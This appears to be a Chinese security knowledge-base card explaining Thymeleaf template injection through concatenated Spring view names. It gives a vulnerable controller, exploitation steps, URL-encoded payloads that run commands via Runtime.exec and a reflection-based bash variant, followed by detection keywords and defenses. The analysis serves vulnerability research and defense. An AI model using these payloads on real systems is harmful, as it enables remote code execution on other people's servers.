---
id: web-java-expression-spel-thymeleaf-viewname-concat-fragment-ssti
title: Thymeleaf 拼接视图名 Fragment 注入：前后缀夹住输入时必须 __${...}__ 预处理的 SSTI
type: scenario
domain: web
path: web/java/expression/spel
technique: thymeleaf-concat-viewname-fragment-ssti
tags:
- ssti
- thymeleaf
- spring
- spel
- view-name
- fragment
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V898
  verified_at: '2026-11-17T09:58:09+08:00'
  notes: '已对照原文及 13 张截图核对：拼接视图名 user/+lang+/welcome 场景必须 __${...}__ 预处理；PoC、Scanner 回显、:: 留空仍执行均与图 02/03/04/09 一致。dedup 对比既有 fully-controlled 视图名卡（append_scenario 判定成立，触发形态不同）。原文未标注受影响版本，未设置 versions。'
url: /docs/web/java/expression/spel/web-java-expression-spel-thymeleaf-viewname-concat-fragment-ssti/
draft: false
kb_aliases:
- Thymeleaf 视图名拼接 SSTI
- spring-view-manipulation
- Thymeleaf Fragment 注入
- __${}__::x
- 视图名预处理表达式
---

## 一句话结论

Spring MVC Controller 把用户输入拼接进视图名（固定前缀/后缀，如 `return "user/" + lang + "/welcome"`）时，只要输入里带 `::`，Thymeleaf 就进入 fragment 表达式解析流程；由于表达式被夹在模板路径中间，必须以 `__${...}__` 预处理语法包裹——Thymeleaf 会先执行其中的 SpEL 再替换回字符串——造成任意命令执行。

## 原理

1. `ThymeleafView#renderFragment` 先判断视图名是否包含 `::`，不包含就按整串模板名找模板文件（拼接型输入会直接报模板不存在），包含才进入 fragment 表达式解析。
2. 片段解析调用链：`StandardFragmentProcessor.computeStandardFragmentSpec` → `FragmentSelectionUtils.parseFragmentSelection` → `StandardExpressionPreprocessor.preprocess`。
3. `preprocess()` 先检查输入是否含预处理定界符 `_`（即 `__...__` 语法）：不含就直接原样返回；含则把 `__${...}__` 内部文本交给 `StandardExpressionParser.parseExpression` 解析并 `execute(..., PREPROCESSING)` 求值，再把结果替换回原串。
4. 拼接型场景（`user/` + 输入 + `/welcome`）下，裸 `${...}` 处在模板路径中间，不是能被整体解析的表达式：`StandardFragmentProcessor` 对整串 `templateNameExpression` 求值时直接抛 "Could not parse as expression"，所以 `${...}` 不生效。
5. 而 `__${...}__` 在 preprocess 阶段先执行：例如 `id` 命令输出经 `Scanner.next()` 取出后替换进字符串，模板名变为 `user/<命令输出>::x/welcome`，随后 `internalParseFragmentSelection` 以 `::` 正常拆分 templateName 与 fragmentSpec。因此拼接场景中 `__${...}__` 是必要条件。
6. `::` 后写 `.x` 或干脆留空都能执行：代码在抛 fragment 解析异常之前已经执行完，只是响应变成异常页。
7. Spring 集成下 Thymeleaf 用 SpEL 求值，支持 `T(...)` 静态调用与 `new`，可执行任意 Java 表达式。

## 触发条件

- `@Controller`（非 `@RestController`）返回的视图名由「固定前缀 + 用户输入 + 固定后缀」拼接而成，用户输入段能注入 `::` 与 `__${...}__`。
- ThymeleafViewResolver 正常生效，模板引擎允许表达式求值（Spring 集成默认允许 SpEL）。
- 完全可控（`return lang;`）的入口同样成立，且此时无需 `__${}__` 包裹，见「变体与关联」。

## 利用步骤

1. 找到拼接视图名的接口：正常值返回「模板不存在」报错，说明视图名映射受控。
2. 用 `__${7*7}__::x` 观察是否出现 fragment 解析异常或预替换痕迹。
3. 回显执行命令：用 `Scanner` 读取命令输出并将其作为预处理结果拼进模板名，错误页会带出结果。
4. 无回显时改用写文件 payload（`touch` 等）验证。

## PoC

漏洞 Controller：

```java
@GetMapping("/path")
public String path(@RequestParam String lang) {
    return "user/" + lang + "/welcome"; //template path is tainted
}
```

URL 编码后的回显命令执行：

```text
/path?lang=__$%7bnew%20java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(%22id%22).getInputStream()).next()%7d__::.x
```

无回显写文件（`::` 后留空亦可）：

```text
/path?lang=__$%7bnew%20java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(%22touch%20executed%22).getInputStream()).next()%7d__::
```

预期效果：命令执行后响应报 `Could not parse as fragment selection` 或模板不存在，但命令已生效。

## 变体与关联

- 反射版 payload，绕开直接 `T(java.lang.Runtime)` 写法：`__${new java.util.Scanner(Class.forName("java.lang.Runtime").getMethod("exec",T(String[])).invoke(Class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(Class.forName("java.lang.Runtime")),new String[]{"/bin/bash","-c","id"}).getInputStream()).next()}__::x`。
- 完全可控场景（`return lang;`，无前后缀）不需要 `__${}__`：`${expr}::x`、`*{expr}::x`、`${{expr}}::x`、`*{{expr}}::x` 均可直接执行，因为 `${...}` 位于模板名开头时可作为合法片段表达式的一部分被解析。该形态见 [[web-java-expression-spel-thymeleaf-viewname-preprocessing-ssti]]。
- `::` 之后的片段选择器同样有独立的二次表达式解析注入点，见 [[web-java-expression-spel-thymeleaf-fragment-selector-ssti]]。
- URI 路径经默认视图名推导进入同一 sink 的入口见 [[web-java-expression-spel-thymeleaf-uripath-default-viewname-ssti]]。

## 检测与防御

- 检测：请求参数/视图名中出现 `__${`、`::`、`T(java.lang.Runtime)`、`Scanner`、`Class.forName`；异常日志出现 `Could not parse as fragment selection` 且同时伴随表达式语法。
- 防御：不要用用户输入拼接视图名；视图名走固定白名单映射；模板目录只读；对 `__${...}__`、`::` 等预处理/片段语法做输入校验。
